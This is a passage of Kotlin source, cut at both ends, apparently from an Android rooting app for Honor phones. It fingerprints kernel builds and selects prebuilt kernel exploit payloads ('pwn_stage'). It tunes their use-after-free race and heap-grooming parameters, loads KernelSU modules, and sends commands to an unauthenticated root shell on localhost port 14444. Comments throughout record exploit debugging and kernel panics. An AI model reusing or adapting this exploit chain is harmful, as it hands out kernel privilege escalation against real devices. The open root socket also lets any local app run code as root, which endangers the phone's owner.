            Thread.sleep(500)
            val c = suLocal("$LSPCTL status 2>&1")
            if (c.contains("LSPosed", ignoreCase = true) &&
                !c.contains("cannot connect", ignoreCase = true)) {
                daemonOnline = true
                logSink?.invoke("LSP_DAEMON_RESTARTED_AFTER_SOFT_REBOOT")
                break
            }
        }
        if (!daemonOnline) return@runCatching "DAEMON_START_FAILED"
        // 如实记录 system_server 是否已连接；daemon 晚于 system_server fork 时仍可能 not connected。
        val sysText = suLocal("$LSPCTL status 2>&1")
        if (sysText.contains("System server: connected", ignoreCase = true)) {
            "STARTED_CONNECTED"
        } else {
            logSink?.invoke("LSP_DAEMON_ONLINE_BUT_SYS_NOT_CONNECTED")
            "STARTED_SYS_NOT_CONNECTED"
        }
    }

    private fun execDenied(r: ExecResult): Boolean {
        val text = r.stdout + r.stderr
        // 【2026-12-31 MAA-AN10 实测】han_su 的 "no response" 是命令跑太久客户端超时，
        // 守护进程本身还活着（服务端 shell 仍在继续执行）；不能当成通道被拒去触发
        // kill/重建 14444，否则会误报「su 掉了 / 无可用 Root 通道」。
        if (text.contains("no response from 127.0.0.1", ignoreCase = true)) return false
        return r.exitCode == 126 || r.exitCode == 127 ||
            text.contains("inaccessible", ignoreCase = true) ||
            text.contains("not found", ignoreCase = true) ||
            text.contains("denied", ignoreCase = true) ||
            text.contains("not permitted", ignoreCase = true) ||
            text.contains("rejected", ignoreCase = true) ||
            text.contains("not allowed", ignoreCase = true) ||
            text.contains("read-only", ignoreCase = true)
    }

    /** 以 root 执行命令：14444 root socket → 本地 su → Shizuku su（不把 Shell 授权当唯一通道） */
    private fun execRoot(cmd: String, timeoutMs: Int = 30_000): ExecResult {
        val quoted = cmd.replace("'", "'\\''")
        val attempts = listOf(
            { execRootSocket(cmd, timeoutMs) },
            { execLocalRoot(cmd, timeoutMs) },
            { exec("su -c '$quoted'", timeoutMs) }
        )
        var last: ExecResult? = null
        var sawAuthRejection = false
        for (run in attempts) {
            val r = runCatching { run() }.getOrNull() ?: continue
            last = r
            if (isSuAuthRejection(r)) sawAuthRejection = true
            if (!execDenied(r)) return r
        }
        if (sawAuthRejection) {
            notifySuAuthRequired("execRoot su 通道被管理器拒绝")
        }
        return last ?: throw IllegalStateException("无可用 Root 通道")
    }

    /** 直接连接 root_payload 暴露的 127.0.0.1:14444 root shell */
    private fun execRootSocket(cmd: String, timeoutMs: Int): ExecResult {
        val socket = java.net.Socket()
        try {
            socket.connect(java.net.InetSocketAddress("127.0.0.1", 14444), 3_000)
            socket.soTimeout = timeoutMs
            val writer = socket.getOutputStream().bufferedWriter()
            writer.write(cmd)
            writer.write("\n")
            writer.flush()
            socket.shutdownOutput()
            val out = socket.getInputStream().bufferedReader().use { it.readText() }
            val result = ExecResult(0, out, "")
            logExec(cmd, result, "socket:14444")
            return result
        } finally {
            runCatching { socket.close() }
        }
    }

    /** App 直接调用 su（KernelSU 已授权时可用）。
     *  【坑】App 进程 PATH 里通常没有 su，直接 ProcessBuilder("su") 会报
     *  "Cannot run program su: error=2"。这里按绝对路径逐个兜底。 */
    private fun execLocalRoot(cmd: String, timeoutMs: Int, log: Boolean = true): ExecResult {
        val candidates = listOf(
            // /system/bin/su 是 su_compat 唯一识别的 SU_PATH，放首位；
            // /data/adb/ksu/bin/su 实际是指向 ksud 的符号链接，App 无权执行且不被 su_compat 拦截。
            "/system/bin/su",
            "/system/xbin/su",
            "/sbin/su",
            "/su/bin/su",
            "/data/adb/ksu/bin/su",
            "su"
        )
        var lastError: Throwable? = null
        var lastResult: ExecResult? = null
        for (su in candidates) {
            val p = try {
                ProcessBuilder(su, "-c", cmd).redirectErrorStream(true).start()
            } catch (e: Throwable) {
                lastError = e
                continue
            }
            val out = StringBuilder()
            val reader = Thread {
                // 【坑 2026-12-26】超时后主线程 p.destroy() 会关闭 stdout，reader 线程
                // 正卡在 readLine() 时会抛未捕获的 InterruptedIOException 直接让 App 闪退。
                // 这里必须吞掉所有读取异常，只保留已读到的输出。
                runCatching {
                    BufferedReader(InputStreamReader(p.inputStream)).use { br ->
                        br.forEachLine { out.appendLine(it) }
                    }
                }
            }
            reader.isDaemon = true
            reader.start()
            val finished = p.waitFor(timeoutMs.toLong(), java.util.concurrent.TimeUnit.MILLISECONDS)
            if (!finished) {
                try { p.destroy() } catch (_: Throwable) {}
                runCatching { reader.join(500) }
                throw IllegalStateException("root 命令超时")
            }
            reader.join(1000)
            val result = ExecResult(p.exitValue(), out.toString(), "")
            if (log) logExec(cmd, result, "su:local:$su")
            // 【坑】/data/adb/ksu/bin/su 对 App 常不可读，会先返回 Permission denied；
            // 旧逻辑在这里直接 return，根本不会试 /system/bin/su，导致已授权仍判无 Root。
            if (!execDenied(result)) return result
            lastResult = result
        }
        return lastResult ?: throw IllegalStateException("未找到 su：${lastError?.message ?: "路径均不可用"}")
    }

    /**
     * 读取设备信息，用于兼容性校验（机型/内核/开机时长/KSU 状态）。
     * 这些属性在 App 沙箱内即可直接读取，不依赖 Shizuku 授权——
     * getprop=Build.MODEL、uname=System.getProperty("os.version")、/proc/uptime、/proc/modules 均普通可读。
     */
    fun deviceInfo(): DeviceInfo {
        val model = try { android.os.Build.MODEL } catch (e: Throwable) { "" }
        val uname = try { System.getProperty("os.version")?.trim() ?: "" } catch (e: Throwable) { "" }
        // ro.build.display.id 在普通 App 沙箱内可读，荣耀 MagicOS 上就是完整系统版本串
        val systemRaw = try {
            android.os.Build.DISPLAY?.trim()?.ifEmpty { android.os.Build.VERSION.RELEASE } ?: android.os.Build.VERSION.RELEASE
        } catch (e: Throwable) { android.os.Build.VERSION.RELEASE }
        // MagicOS 展示：去掉前缀里的机型串（MAG-AN00），只留版本号
        val system = if (model.isNotEmpty() && systemRaw.startsWith(model, ignoreCase = true))
            systemRaw.substring(model.length).trim().ifEmpty { systemRaw }
        else systemRaw
        // /proc/uptime 在部分 App 沙箱下不可读，改用系统 API（含深度睡眠，等价于开机至今）
        val uptime = try { android.os.SystemClock.elapsedRealtime() / 1000L } catch (e: Throwable) { 0L }
        val ksuLoaded = try {
            java.io.File("/proc/modules").readText().contains("kernelsu", ignoreCase = true)
        } catch (e: Throwable) { false }
        return DeviceInfo(model, system, uname, uptime, ksuLoaded)
    }

    enum class KernelMode { TARGET_515194, TARGET_515180, KSU_510, UNSUPPORTED }

    data class DeviceInfo(val model: String, val systemVersion: String, val kernel: String,
                          val uptimeSec: Long, val ksuLoaded: Boolean) {
        /**
         * 5.15.194/5.15.180 走各自内置 payload + ko_patch；5.10.* 走 143204 竞态链（pwn_stage_510 + ko_patch）；其他内核拦截。
         * 【放宽哈希】同一安卓大版本的内核通常是同一份 GKI 构建，但实测 5.15.194 的不同构建
         * （MAG-AN00 gd1cdcc28f0f7 vs AMM-AN00 gef70c8ac1ab0）符号地址整体偏移且
         * sk_buff/io_ring_ctx/task_struct 布局不同，必须按完整构建串分流 payload。
         */
        val kernelMode: KernelMode
            get() = when {
                kernel.startsWith("5.15.194-") -> KernelMode.TARGET_515194
                kernel.startsWith("5.15.180-") -> KernelMode.TARGET_515180
                kernel.startsWith("5.10.") -> KernelMode.KSU_510
                else -> KernelMode.UNSUPPORTED
            }
        /** 兼容行展示用：完整内核版本串（含构建哈希），便于反馈时定位具体构建 */
        val kernelDisplay: String
            get() = kernel.ifEmpty { "-" }
        /** 兼容行只显示数字部分，如 5.15.194 / 5.10.236 / 6.1.157 */
        val kernelShort: String
            get() = Regex("^\\d+\\.\\d+\\.\\d+").find(kernel)?.value ?: kernel.ifEmpty { "-" }
        val supportedKernel: Boolean
            get() = kernelMode != KernelMode.UNSUPPORTED &&
                // 【2026-12-26 实机验证结论】parrot 量产核（X50 / 60 Plus）竞态稳态只有
                // rmem=1344 假阳性门限、零次 rmem=0，排空 behind 后队列始终为空，
                // 当前提权原语无可用 UAF 悬挂引用；不再尝试，直接按内核不匹配拦截。
                !kernel.contains("g839eb53a56c3") && !kernel.contains("g4b262e5255ed")
        val pwnAsset: String
            get() = when (kernelMode) {
                KernelMode.TARGET_515180 -> "pwn_stage_180"
                KernelMode.TARGET_515194 ->
                    // 同为 5.15.194 但不同 GKI 构建的符号地址与 BTF 结构布局不同，必须按完整构建串分流，
                    // 否则 stage A 用错 slide 基准会算出非 2MB 对齐的 slide → QUARANTINE（防 panic）。
                    // gd1cdcc28f0f7 = 90GT/荣耀200/MAA；gef70c8ac1ab0 = 荣耀300。
                    if (kernel.contains("gef70c8ac1ab0")) "pwn_stage_amm"
                    else "pwn_stage"
                KernelMode.KSU_510 ->
                    // 5.10 GKI 构建的 143204 参数不同（fair_sched_class / security_hook_heads / 5 个 cfi_jt），
                    // 按完整构建串分流，避免用错 slide 基准导致提权失败（stage A slide_ok=0）。
                    // g240cf8782771 = AGI-AN00/X60 GT 5.10.252，符号地址整体偏移，单独标定。
                    if (kernel.contains("g240cf8782771")) "pwn_stage_240cf"
                    // gfb0096ef85d2 = AGI-AN00/X60 GT 10.0.0.175 的 5.10.236 内核：
                    // 从官方 OTA v875329 还原 135687 个 kallsyms，与 240cf 仅 14 个符号小幅偏移
                    // (-0x4760~+0x80)，结构偏移完全一致，按同相位编译 pwn_stage_240cf_agi175。
                    else if (kernel.contains("gfb0096ef85d2")) "pwn_stage_240cf_agi175"
                    // REP-AN00 g3c84ac3cc469：从官方 OTA v879405 还原 140058 个 kallsyms 逐项核对，
                    // 与 g3f22bda13048 仅 3 个 .data 符号各差 -0x40（fair_sched_class /
                    // security_hook_heads / anon_pipe_buf_ops），已单独编译 pwn_stage_510_rep。
                    else if (kernel.contains("g3c84ac3cc469")) "pwn_stage_510_rep"
                    else if (kernel.contains("g3f22bda13048")) "pwn_stage_510_g3f22bd"
                    else "pwn_stage_510"
                else -> "pwn_stage"
            }
        /**
         * vermagic 必须跟设备实际内核 release 完全一致，否则 insmod 报 "vermagic mismatch"。
         * 放宽哈希后不能再用内置常量，改用设备内核串 + 固定的 SMP/modversions 后缀。
         */
        val koVermagic: String
            get() = "$kernel SMP preempt mod_unload modversions aarch64"
        /** 按内核构建串与 GKI 分支选择 ABI 匹配的 ko：5.10 用官方 5.10 预编译 ko，AMM 用单独编译 ko，其余沿用 Magic5 ko。 */
        val koAsset: String
            get() = when {
                // 【2026-12-24 LGE-AN00 根因】5.10 不能硬套为 5.15 编译的 ksu-magic5 ko：
                // 符号名不同（_printk vs printk、__alloc_pages vs __alloc_pages_nodemask、
                // __cfi_slowpath_diag vs __cfi_slowpath、__clean_dcache_area_pou/poc），且
                // 5.10 没有 set_cred_ucounts / cred->ucounts 字段，硬加载要么 Unknown symbol
                // 拒载，要么按错 cred 偏移写坏凭据。改用 KernelSU 官方 v3.3.2 release 的
                // 5.10 预编译 ko（原生 5.10 结构布局与符号，原生 UAPI=7，与官方 v3.3.2 管理器配套）。
                kernelMode == KernelMode.KSU_510 ->
                    // 【2026-12-25 REA-AN00 根因】官方 GKI 5.10.252 ko 按 GKI task_struct 布局
                    // 编译（pid=0x5c8/cred=0x780/fs=0x7b8），而 REA 厂商 5.10.236 内核实际为
                    // pid=0x5f8/cred=0x7b8/fs=0x7f0，setup_mount_ns 把 cred 当 fs 操作导致
                    // [6/7] insmod 直接 panic 重启。改用 ACK 5.10.236 + REA 真实 config 编译的
                    // 专用 ko（_Static_assert 与反汇编双重校验布局，UAPI6 匹配 SukiSU Nova 35000）。
                    // 【2026-12-29 LGE-AN00 6/7 假死/关机根因】g49e82b2e0691 与 REA/ALT 同为
                    // 荣耀厂商 5.10.236-android12-9 taro 内核，task_struct 布局是
                    // pid=0x5f8 / cred=0x7b8 / fs=0x7f0，而非官方 GKI 5.10.252 ko 假定的
                    // pid=0x5c8 / cred=0x780 / fs=0x7b8。12-29 12:16  patched=237/unresolved=0
                    // 后 332 ko 能 insmod 但立刻假死关机，正是 setup_mount_ns 把 cred 当 fs
                    // 写坏内核；ko_patch 只补 UND 符号/vermagic/UAPI，救不了结构布局错位。
                    // 改用 ACK 5.10.236 + 厂商偏移编译的 REA ko（vermagic 由 ko_patch 重定位，
                    // UAPI 由 ko_patch 对齐管理器），与同布局的 REA-AN00 / LGE-AN10 一致。
                    // 【2026-12-31 REA-AN00 9.0.0.220 ga88335e8db40 根因】新构建串不在白名单时
                    // 落到 GKI 5.10.252 的 332 ko，[6/7] kernelsu_init→escape_to_root_for_init
                    // 调 commit_creds+0x2cc 触发 BUG、模块卡 Loading、su 永不就绪。荣耀 taro
                    // 5.10.236-android12-9 全系均为厂商布局（pid=0x5f8/cred=0x7b8/fs=0x7f0），
                    // 按内核串前缀统一选 REA ko，避免后续新构建再回落到 GKI ko。
                    if (kernel.contains("5.10.236-android12-9-")) "ksu-rea-g3f22bda.ko"
                    else "ksu-332-android12-510.ko"
                kernel.contains("gef70c8ac1ab0") -> "ksu-amm-gef70c8a.ko"
                else -> "ksu-magic5-35257-uapi6.ko"
            }
    }

    /**
     * 把 assets/bin 里的二进制和 ko 释放到 App 外部专属目录，
     * 再由 Shizuku shell 拷贝到 /data/local/tmp 并 chmod 755。
     * 该目录 App 可写、shell 可读，无需 MANAGE_EXTERNAL_STORAGE。
     */
    fun releaseAssets(context: Context): Result<Unit> = runCatching {
        // app 专属外部目录：app 可写，Shizuku(shell) 可读，无需 MANAGE_EXTERNAL_STORAGE
        val extDir = context.getExternalFilesDir(null)
            ?: throw IllegalStateException("外部存储不可用")
        // 先清掉上一轮残留进程，避免 cp 到正在执行的二进制时报 Text file busy
        // 同时删除陈旧的 KASLR/标记文件：重启后 KASLR 重新随机化，旧 slide 会导致
        // pwn_stage stage2 写错内核地址触发 panic，必须每次从干净状态开始
        // 【2026-12-26 跨版本污染防护】所有 pwn_stage 启动时都会读 /data/local/tmp/pwn_opts
        // 并 setenv(...,1) 覆盖外部传入的 env；旧实验包写入的 pwn_opts / pwn_crash_combo /
        // han_lsp_prestart* 与旧机型专用 payload 若不清理，会静默影响新版本的竞态参数。
        // 每次一键 Root 的 [1/7] 统一清掉，再释放当前包自带的全部二进制。
        // 释放前先清掉残留进程并确认全部退出，避免 cp 时报 Text file busy 或新旧进程叠跑
        // （pwn_stage 忽略 SIGTERM，必须用 SIGKILL，详见 killPwn 注释）
        killPwn(killPayload = true)
        exec(
            // 【2026-12-29】删除前先备份上一次的 pwn_auto.log：若上次在 3/7 阶段被内核
                // panic 重启打断，这份日志仍保留着重启前最后的 STEP/STEPB* 行，是唯一定位现场。
                "if [ -s $DEV/pwn_auto.log ]; then cp -f $DEV/pwn_auto.log $DEV/pwn_prev.log; fi; " +
                "rm -f $DEV/SLIDE_FLAG $DEV/ROOTED_FLAG $DEV/pwn_auto.log " +
                "$DEV/pwn_opts $DEV/pwn_crash_combo $DEV/han_lsp_prestart.sh $DEV/han_lsp_prestart.out " +
                "$DEV/pwn_stage_510_ali $DEV/pwn_stage_510_alt $DEV/ksu-332-android13-510.ko; sleep 0.2"
        )
        // 固实压缩的 10 份 pwn payload 先还原到 extDir（逐字节 + SHA-256 校验），
        // 下方循环再随其它二进制一起拷到 /data/local/tmp。
        extractPwnPack(context, extDir)
        val list = (context.assets.list("bin") ?: emptyArray()).filter { it != "pwn_pack.bin" }
        for (name in list) {
            val publicFile = java.io.File(extDir, name)
            context.assets.open("bin/$name").use { input ->
                publicFile.outputStream().use { out -> input.copyTo(out) }
            }
            // 路径去空格处理：sh -c 里用引号包裹
            val src = publicFile.absolutePath
            val res = exec("rm -f $DEV/$name; cp '$src' $DEV/$name && chmod 755 $DEV/$name", timeoutMs = 30_000)
            if (res.exitCode != 0) throw IllegalStateException("release $name failed: ${res.stderr}")
        }
        // 两套 payload 都随包发布，按当前内核把其中一份落为 /data/local/tmp/pwn_stage，
        // 保持进程名不变，便于 pkill/pgrep 与既有日志链路继续工作。
        val selected = deviceInfo().pwnAsset
        val selectedSrc = java.io.File(extDir, selected).absolutePath
        val selectRes = exec("cp '$selectedSrc' $PWN && chmod 755 $PWN", timeoutMs = 30_000)
        if (selectRes.exitCode != 0) throw IllegalStateException("select $selected failed: ${selectRes.stderr}")
    }

    /**
     * 固实压缩 payload 包解包（assets/bin/pwn_pack.bin）。
     *
     * 10 份静态链接的 pwn_stage* 共享同一套 NDK libc 与绝大部分 exploit 代码，
     * 单独 deflate 后合计 9.43 MB；按 CHUNK=2048 字节交错后合并为单个 zlib 流，
     * 让 32KB LZ77 窗口跨文件命中相同代码段，压到 1.85 MB（-7.6 MB）。
     * 解包后逐字节还原原版二进制并校验 SHA-256，确保与未打包版本行为完全一致，
     * 不改动任何 exploit C 代码；任何损坏都会直接抛错，绝不执行坏二进制。
     */
    private fun extractPwnPack(context: Context, extDir: File) {
        data class Entry(val name: String, val length: Int, val sha256: String)
        val entries = mutableListOf<Entry>()
        var chunk = 2048
        val tmp = java.io.File(extDir, "pwn_pack.tmp")
        context.assets.open("bin/pwn_pack.bin").use { raw ->
            val header = StringBuilder()
            while (true) {
                val b = raw.read()
                if (b < 0) throw IllegalStateException("pwn_pack header truncated")
                header.append(b.toChar())
                if (header.length >= 5 && header.substring(header.length - 5) == "\n---\n") break
            }
            for (line in header.toString().trim().split('\n')) {
                val p = line.split(' ')
                when (p[0]) {
                    "HAN_PWN_PACK" -> require(p[1] == "1") { "unsupported pwn_pack version ${p[1]}" }
                    "CHUNK" -> chunk = p[1].toInt()
                    "FILE" -> entries.add(Entry(p[1], p[2].toInt(), p[3]))
                }
            }
            require(entries.isNotEmpty() && chunk > 0) { "invalid pwn_pack header" }
            val outputs = mutableListOf<java.io.OutputStream>()
            try {
                // BufferedReader 会预读底层流，这里按字节读完头部后直接把 raw 交给 InflaterInputStream
                java.util.zip.InflaterInputStream(raw).use { inf ->
                    tmp.outputStream().use { out -> inf.copyTo(out, 64 * 1024) }
                }
                for (e in entries) {
                    outputs.add(java.io.File(extDir, e.name).apply { delete() }.outputStream())
                }
                val buf = ByteArray(chunk)
                java.io.FileInputStream(tmp).use { fin ->
                    val maxLen = entries.maxOf { it.length }
                    var off = 0
                    while (off < maxLen) {
                        for (i in entries.indices) {
                            val want = minOf(chunk, entries[i].length - off)
                            if (want <= 0) continue
                            var got = 0
                            while (got < want) {
                                val n = fin.read(buf, got, want - got)
                                if (n < 0) throw IllegalStateException("pwn_pack stream truncated")
                                got += n
                            }
                            outputs[i].write(buf, 0, want)
                        }
                        off += chunk
                    }
                    if (fin.read() >= 0) throw IllegalStateException("pwn_pack trailing bytes")
                }
                outputs.forEach { it.flush(); it.close() }
                outputs.clear()
                val md = java.security.MessageDigest.getInstance("SHA-256")
                for (e in entries) {
                    val digest = md.digest(java.io.File(extDir, e.name).readBytes())
                    val actual = digest.joinToString("") { "%02x".format(it) }
                    if (!actual.equals(e.sha256, ignoreCase = true)) {
                        throw IllegalStateException("pwn_pack SHA-256 mismatch: ${e.name} $actual != ${e.sha256}")
                    }
                }
            } finally {
                outputs.forEach { runCatching { it.close() } }
                tmp.delete()
            }
        }
    }

    /**
     * 严格还原 uarbuild/auto_run.sh 的"开机满 3 分钟 + 连续 3 次稳定"机制：
     *   sys.boot_completed == 1 && uptime >= 180 && idle >= 550
     * 三个条件同时满足才记 1 次稳定；任意一次不满足立刻清零重来；
     * 连续 stableRounds(3) 次满足才返回；每轮固定 sleep 8s；最多 maxRounds(90) 轮。
     * idle 取自真实命令 `top -b -n 1 -m 1 2>/dev/null | sed -n '4p'` 中的 `NNN%idle`，
     * 而不是 /proc/loadavg 近似值（原脚本实测 18:26 出现 idle 9->579 波动，单次高会误判）。
     */
    fun waitForIdle(
        minUptimeSec: Long = 180,
        minIdle: Int = 550,
        stableRounds: Int = 3,
        maxRounds: Int = 90,
        onProgress: (String) -> Unit
    ) {
        // 兼容 "93%idle" / "93% idle" / "93.0%idle" 等 toybox top 输出格式
        val idleRe = Regex("""(\d+(?:\.\d+)?)%?\s*idle""", RegexOption.IGNORE_CASE)
        var stable = 0
        var firstEligibleRound = 0
        for (round in 1..maxRounds) {
            val boot = execSafe("getprop sys.boot_completed").trim()
            val uptime = execSafe("cat /proc/uptime").trim().split(" ")
                .firstOrNull()?.toDoubleOrNull()?.toLong() ?: 0L
            val topLine = execSafe("top -b -n 1 -m 1 2>/dev/null | sed -n '4p'")
            val idle = idleRe.find(topLine)?.groupValues?.get(1)?.toDoubleOrNull()?.toInt() ?: 0

            if (boot == "1" && uptime >= minUptimeSec && firstEligibleRound == 0) {
                firstEligibleRound = round
            }
            // 开机已满足但 idle 长时间不达标：直接终止，避免一直空等
            if (firstEligibleRound > 0 && round - firstEligibleRound >= 20 && stable < stableRounds) {
                throw IllegalStateException(
                    "CPU 负载持续偏高（idle<$minIdle%），请关闭高占用应用后稍后再试"
                )
            }

            val ok = boot == "1" && uptime >= minUptimeSec && idle >= minIdle
            stable = if (ok) stable + 1 else 0

            onProgress("等待稳定 [$round/$maxRounds] boot=$boot uptime=${uptime}s " +
                       "idle=${idle}% 门槛=$minIdle% stable=$stable/$stableRounds")

            if (stable >= stableRounds) return
            Thread.sleep(8000)
        }
        throw IllegalStateException(
            "等待稳定超时：${maxRounds} 轮内未达成 " +
            "boot=1 && uptime>=${minUptimeSec}s && idle>=${minIdle}% 连续 ${stableRounds} 次"
        )
    }

    /**
     * 软重启（userspace reboot）后同一 boot_id 内恢复 Root 通道：
     * 持续等待 su 就绪，并反复尝试把 14444 守护拉回 u:r:ksu:s0 域。
     * 最多等待 timeoutMs；调用方据此决定界面显示“已 Root”还是“Root 已丢失”。
     */
    fun recoverAfterSoftReboot(timeoutMs: Long = 90_000L): Boolean {
        val deadline = System.currentTimeMillis() + timeoutMs
        var round = 0
        while (System.currentTimeMillis() < deadline) {
            // 只认 KernelSU su（uid=0 且 u:r:ksu:s0），不把 14444 守护单独当已 Root，
            // 避免 [3/7] 残留 ueventd 域守护误标成功。
            if (isKsuRootReady()) return true
            runCatching { ensureKsuContextDaemon() }
            if (round == 0) runCatching { installSuReviveScripts() }
            round++
            if (System.currentTimeMillis() >= deadline) break
            Thread.sleep(3000)
        }
        val ok = isKsuRootReady()
        if (!ok) dumpHealTrace()
        return ok
    }

    /**
     * 恢复失败时把自愈轨迹导出到 App 日志（远程定位「定向 zygote 重启后丢 root」用）：
     * ①ko 是否还在（/proc/modules 全局可读，区分「硬重启 ko 丢失」与「ko 在但 su/守护坏」）；
     * ②han_zn_activate.log 尾部（HEAL3_* 全程：收敛等待、守护重建、su 修复、复核）；
     * ③han_post_sr_watchdog.log 尾部。文件由 root 创建但 644，Shizuku shell 可读。
     */
    private fun dumpHealTrace() {
        runCatching {
            val t = execSafe(
                "echo '--- ko ---'; grep -i kernelsu /proc/modules 2>/dev/null || echo KO_NOT_LOADED; " +
                    "echo '--- zn_activate ---'; tail -n 80 $DEV/han_zn_activate.log 2>/dev/null; " +
                    "echo '--- post_sr_watchdog ---'; tail -n 20 $DEV/han_post_sr_watchdog.log 2>/dev/null"
            )
            val text = (t ?: "").trim()
            if (text.isNotEmpty()) {
                logSink?.invoke("[heal-trace] " + text.take(4000))
            }
        }
    }

    /**
     * 强制终止残留 pwn_stage 并确认全部退出：
     * 对 pwn_stage 用 SIGKILL (-9) + /proc cmdline 兜底，轮询确认 pgrep 清零。
     * 【2027-01-02 实机纠错】曾尝试改成纯 SIGTERM 以规避 QUARANTINE 后集中 close
     * 触发 panic，但 90GT 12:56 / 13:17 实测证明 **pwn_stage 会忽略 SIGTERM**：
     * 残留进程 state=S 持续存活，每次 QUARANTINE 重试都叠加一个占着 2500+ fd 与
     * kmalloc-2k 槽位的旧进程，直接导致 STAGEA_INVALID / STEP_ALL_FAILED 连续失败。
     * 因此恢复 SIGKILL；同时绝不 SIGKILL root_payload（14444 守护，强杀会遗留
     * 孤儿 LISTEN fd）且绝不用 su 提权补杀 pwn_stage（PR#9 的 root 态补杀回归）。
     * 返回 true 表示 pwn_stage 已彻底清零；false 表示存在 D 态或 root 态等无法清理的残留。
     */
    @Suppress("UNUSED_PARAMETER")
    private fun killPwn(killPayload: Boolean = true): Boolean {
        val d = '$'.toString()
        val targetCmd =
            "pkill -9 -x pwn_stage 2>/dev/null; " +
                "for p in /proc/[0-9]*; do pid=${d}{p##*/}; " +
                "IFS= read -r -d '' a0 < \"${d}p/cmdline\" 2>/dev/null || continue; " +
                "case \"${d}a0\" in */pwn_stage|pwn_stage) kill -9 \"${d}pid\" 2>/dev/null ;; esac; done"
        repeat(30) { _ ->
            exec(targetCmd, timeoutMs = 8_000)
            val alive = execSafe("pgrep -x pwn_stage 2>/dev/null").trim()
            if (alive.isEmpty()) return true
            Thread.sleep(200)
        }
        val remain = execSafe(
            "for pid in ${d}(pgrep -x pwn_stage 2>/dev/null); do " +
                "st=${d}(grep '^State:' /proc/${d}pid/status 2>/dev/null | awk '{print ${d}2}'); " +
                "echo \"pid=${d}pid(state=${d}{st:-?})\"; done"
        ).trim().replace('\n', ' ')
        if (remain.isNotEmpty()) {
            val onlyDState = remain.split(' ').all { it.contains("state=D") }
            logSink?.invoke("[CLEANUP] WARN: SIGKILL 后仍有残留 pwn_stage：$remain" +
                if (onlyDState) "（仅 D 态，SIGKILL 已送达，继续）" else "（可能为 root 态交付中，shell 无权限，不强杀）")
            return onlyDState
        }
        return true
    }

    /** 执行提权：后台 setsid 启动 pwn_stage，轮询结果。
     *  统一走全量扫描；payload 内部已把实机验证成功的 CPU/delay 组合前置，
     *  既保留完整组合覆盖，又优先复现已知命中点。 */
    fun runExploit(onProgress: (String) -> Unit): Result<Unit> = runCatching {
        // 【2026-12-24 20:23 旧方案教训，2026-12-25 纠正】
        // 旧 lgeTargeted 只看 19:15 一次成功 + 20:03 两次命中就锁死 {2,3,6,4} 非扫描模式
        // （并把 delay 缩到 40~80us、删掉 84~208us）。但 20:03 那两次其实全是 'B' 哨兵
        // STAGEA_INVALID 假命中；且 12-25 05:50 全量扫描日志实证：{2,3,6,4} 扫满 3 pass 未中，
        // 真正命中 Stage A 和 PWN_SUCCESS 的是第 3 组 {0,5,6,4}（old=0 morph=5 v=6 q=4）。
        // 现改回 REBIRTH_SCAN=1 全量 32 组扫描（成功组合仍前置：{2,3,6,4} 第 0 组、{0,5,6,4} 第 3 组，
        // 05:50 实测 11s 即切到第 3 组）+ 完整 40 档 delay（40~208us）+ prefill=2560/groom=40ms。
        // 保留的优化仅有：'B' 哨兵 QUARANTINE 重试时在【全量扫描模式下】轮换 prefill/groom 相位，
        // 不再锁 CPU 组合、不裁剪 delay 表。
        val lgeKernel = deviceInfo().kernel.contains("g49e82b2e0691")
        // X60 GT 两档内核（10.0.0.200 g240cf8782771 / 10.0.0.175 gfb0096ef85d2）共用
        // 240cf 相位与 Stage B 4 分钟预算（对应 payload 均基于 pwn_stage_240cf.c 编译）。
        val agi240Kernel = deviceInfo().kernel.contains("g240cf8782771") ||
            deviceInfo().kernel.contains("gfb0096ef85d2")
        // 【2026-12-26 AMM-AN00 荣耀300 / LGE-AN00】三簇 1+3+4 平台
        // Stage A cross-cache 窗口偏窄，QUARANTINE 重试时轮换 prefill/groom 相位，
        // 并把重试上限从 2 提到 6、Stage B 预算放到 240s（12-21 AMM 成功案例 Stage B 182s）。
        val slowSoc = deviceInfo().kernel.contains("gef70c8ac1ab0") ||
            lgeKernel
        fun slowScanEnv(phase: Int): String {
            val prefills = intArrayOf(2560, 2304, 2816, 2176, 2944, 2432, 2688)
            val grooms = intArrayOf(40, 25, 60, 45, 30, 50, 35)
            val p = prefills[phase % prefills.size]
            val g = grooms[phase % grooms.size]
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 " +
                "REBIRTH_PREFILL_PLAIN=$p REBIRTH_GROOM_WAIT_MS=$g "
        }
        // 5.15.194/180 默认 payload（pwn_stage）：Stage A 一次性喷 24 个 attached 环，
        // 不认 REBIRTH_PREFILL_PLAIN/REBIRTH_GROOM_WAIT_MS，但支持 REBIRTH_DELAYS。
        // 【2026-12-26 PGT-AN00 20:05】真 rmem=0 root=1 命中 3 次，但读回全是自身 'B'；
        // QUARANTINE 重试时轮换 delay 邻域，优先覆盖实战命中档 68~112us，再补其余档。
        fun phase515Env(phase: Int): String {
            val delays = arrayOf(
                "68,72,76,80,84,88,92,96,104,112",
                "40,44,48,52,56,60,64,120,128,136",
                "144,152,160,176,192,208,76,84,96"
            )
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 REBIRTH_DELAYS=${delays[phase % delays.size]} "
        }
        val is515Default = deviceInfo().kernel.startsWith("5.15.")
        // 5.15.180 (MAA-AN00 g8a5665422aad 等)：12-30 17:36 实测全绿门限 270 次但
        // RACEPOST 恒 rmem=1344 假阳性、0 次 rmem=0，卡在 slab 相位不匹配。
        // pwn_stage_180 已改为运行时支持 REBIRTH_PREFILL_PLAIN / REBIRTH_GROOM_WAIT_MS
        // （默认 2048/20ms 与旧版完全一致），超时后可轮换相位重试，不再只换 delay。
        val is515180 = deviceInfo().kernel.startsWith("5.15.180-")
        fun phase515180Env(phase: Int): String {
            val p = intArrayOf(2048, 2560, 2304, 2816, 1792, 3072)[phase % 6]
            val g = intArrayOf(20, 40, 25, 60, 30, 15)[phase % 6]
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 " +
                "REBIRTH_PREFILL_PLAIN=$p REBIRTH_GROOM_WAIT_MS=$g "
        }
        // X60 GT (g240cf8782771)：【2026-12-29 与 39cf782（12-26 release 1.0.7）完全对齐】
        // 该 commit 的 payload 为 A53843419_262000：编译期固定 CRED_URING_PREFILL_PLAIN=2048、
        // groom 固定 20ms、默认 KP_BEHIND_SIZE=512，不认 REBIRTH_PREFILL_PLAIN/GROOM_WAIT_MS
        // 和 REBIRTH_DELAYS；首轮 512/2560/40 + 完整原生 40 档 delay（40~208），CPU 扫描
        // 2364 在前、0147 在后。二进制、exploit-src 源码和本函数均与 39cf782 逐字一致，
